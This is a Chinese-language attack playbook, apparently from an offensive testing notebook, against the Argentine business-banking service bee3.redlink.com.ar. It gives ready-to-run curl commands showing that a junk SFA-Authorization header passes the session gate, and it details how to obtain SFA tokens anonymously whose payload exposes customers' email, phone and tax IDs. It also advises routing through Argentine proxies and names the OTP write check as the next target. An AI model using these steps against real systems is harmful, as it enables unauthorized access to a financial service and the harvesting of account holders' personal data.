# bee3 09 会话门只校验 SFA-Authorization 头存在性 —— 认证边界错位到业务层

## 0. 一句话

bee3 前端拦截的「Su sesión está vencida」（`codigoResultado=09` + `AuthorizationException`）**不是令牌校验**，只是「`SFA-Authorization` 头存在且非空」的检查。
任意非空垃圾值（`x` / `abc`）就能让该门放行，请求落到后端 istio 服务，由业务代码去解析令牌——解析失败抛 `500 Error 500--Internal Server Error` 或 `500 NPE`。
即：SFA 令牌的签名与格式校验被下沉到了业务代码，网关只做了存在性判断。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 能出到 bee3 域名；**出口必须是阿根廷 IP**（非 AR 常见超时/风控页） |
| 凭据 | **不需要**——本轮全部请求无账号、无 Cookie |
| 已知量 | 一个此前返回 `406/09` 的业务端点（如 `POST /usuarios-bee/rest-api/usuario/empresas`） |
| 工具 | curl（本机有代理时必须 `--noproxy '*'`） |
| 注意 | 目标主机间歇 TCP 超时，需重试；500 不是打挂，而是**放行信号** |

请求头契约（与正常前端一致）：

```
Content-Type: application/json
Accept: application/json
X-Client-Version: 1.0.18
X-BeeRequest-ID: <uuid4>
```

## 2. 三态对照实验（核心判据）

对同一个业务端点、同一请求体，只改 `SFA-Authorization`。

### 2.1 基线：不带头

```bash
curl -sS -i --noproxy '*' -x http://<AR_PROXY> \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H 'X-Client-Version: 1.0.18' -H "X-BeeRequest-ID: $(uuidgen)" \
  --data '{"contexto":"<TENANT>","cuit":"<CUIT>","cuil":"<CUIL>"}' \
  https://bee3.redlink.com.ar/usuarios-bee/rest-api/usuario/empresas
```

```
HTTP/1.1 406 Not Acceptable
{"codigoResultado":"09"}
exception-cause: ar.com.redlink.bee.dao.exception.AuthorizationException   # "Su sesión está vencida"
```

### 2.2 垃圾非空值：只加一个无意义头

```bash
# 与 2.1 完全相同的请求，仅追加：
-H 'SFA-Authorization: x'
```

放行回显（两种，均说明已进入后端业务层）：

```
HTTP/1.1 500 Internal Server Error
Error 500--Internal Server Error
```

或

```
HTTP/1.1 500 Internal Server Error
java.lang.NullPointerException   # 业务代码解析 token 为 null 后 NPE
```

**判据**：状态码从 `406/09` 变成 `500` 或任何业务层异常，即证明 09 门只判头存在性。
若垃圾值仍返回 `406/09`，说明该门真在验签，本条不适用。

### 2.3 真令牌：走匿名签发链路

```bash
# 1) 匿名签发预认证 SFA 令牌（需真实 (CUIT,CUIL) 配对 + 命中 alias）
curl -sS -i --noproxy '*' -x http://<AR_PROXY> \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H 'X-Client-Version: 1.0.18' -H "X-BeeRequest-ID: $(uuidgen)" \
  --data '{"alias":"<ALIAS>","contexto":"<TENANT>","cuit":"<CUIT>","cuil":"<CUIL>","transacciones":["RECUPERO_CLAVE"],"canal":"BEE"}' \
  https://bee3.redlink.com.ar/sfa-bee/rest-api/sfa/alias
```

```
HTTP/1.1 200 OK
{"codigoResultado":"00","descripcionResultado":"OK","sfaToken":"eyJ0eXAiOiJCRUUiLCJhbGciOiJIUzUxMiJ9..."}
```

payload（base64url 明文可读，无需验签）：

```json
{
  "EMAIL": "<REDACTED_EMAIL>",
  "TELEFONO": "<REDACTED_PHONE>",
  "NUMERO_INSCRIPCION": "<REDACTED_CUIL>",
  "USUARIO_LOGIN_ID": "<REDACTED>",
  "USUARIO_SFA_ID": "<REDACTED>",
  "TRANSACCIONES": ["RECUPERO_CLAVE"],
  "OTP_VALIDADO": "false",
  "AUTORIZADO": "false",
  "iss": "BEE3-BACKEND", "aud": "BEE3-BACKEND"
}
```

```bash
# 2) 把该 token 填进同一业务端点
-H 'SFA-Authorization: <sfaToken>'
```

实测行为与 2.2 的垃圾值**一致**（500 / 业务层异常）：令牌被业务层解析，但因为 `OTP_VALIDADO=false` 过不了写面校验。

## 3. 完整链路与终点

```
匿名 /sfa/alias ──200/00──> 预认证 sfaToken（含明文 PII）
        │
        └─> SFA-Authorization: <token> ──越过 09 存在性门──> 后端 istio 业务层
                                                                │
                                             写面（/usuario/clave/recupero 等）
                                                                │
                                             OTP_VALIDADO=false ⇒ 仍 406/09 写不进去
```

结论：本链路打通的是「匿名 → 越过前端会话门 → 到达业务层」，**不等于已可写入**。
写面存在独立的 OTP 校验闸位，是需要继续攻的下一道门。

## 4. 为什么不能只看「带 token 仍 09」就判链路断

kb `bee3-redlink-banca-empresa-3.0-post-sfa-bee-rest-api-sfa-al` 记录过「带 sfaToken 打 `/usuario/clave/recupero` 仍返回 `406/09`，说明 SFA 闸 fail-closed，零写入」。
本次对照显示：**该 09 来自写面自己的 OTP 校验，不是 09 会话门本身**。
两者都无法单凭一次「才返回 09」的观察区分，必须做「空 / 垃圾非空 / 真令牌」三态 + 「读端点 / 写端点」二维对照。

| 观察 | 错误结论 | 正确结论 |
|---|---|---|
| 无头 09 | 门在验签 | 门至少需要头 |
| 垃圾值不再是 09 | 已认证 | 门只判存在性（认证边界错位） |
| 真 token 写面仍 09 | 令牌无效/链路断 | 写面另有 OTP 闸 |
| 垃圾值能到 500、真 token 也能到 500 | 无差别/无效 | 两者都过了门，差别在下游业务逻辑 |

## 5. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 连接超时 / 非标准报文 | 出口不是阿根廷 IP；换 AR 出口并 `--noproxy '*'` |
| 三态全是 406/09 | 该端点门控真在验签；换业务端点重试，或本条不适用 |
| 三态全是 404/000 | 端点路径拼错，或该租户（contexto）无此路由 |
| 加垃圾头返回 400 | 头值格式在边缘层被拒；改用 `x`、`abc`、`Bearer x` 等不同形态做对照 |
| 500 后目标持续异常 | 少发、间隔 ≥2s；500 已足以证明放行，不必反复触发 |

## 6. 与相邻条目的边界

- kb `...sfa-bee-rest-api-sfa-al`（别名签发）：讲的是**令牌怎么匿名拿到**（PII 泄露 + 用户枚举）。本条讲的是**拿到令牌或任意非空头之后，09 门为何放行**，是同一链路的下一环，判据互补而非重复。
- 本条的通用价值：凡遇「09 / AuthorizationException / session expired」型 SFA 门，一律先做空值 vs 垃圾非空值对照，成本极低，可直接定位认证边界是否落在网关上。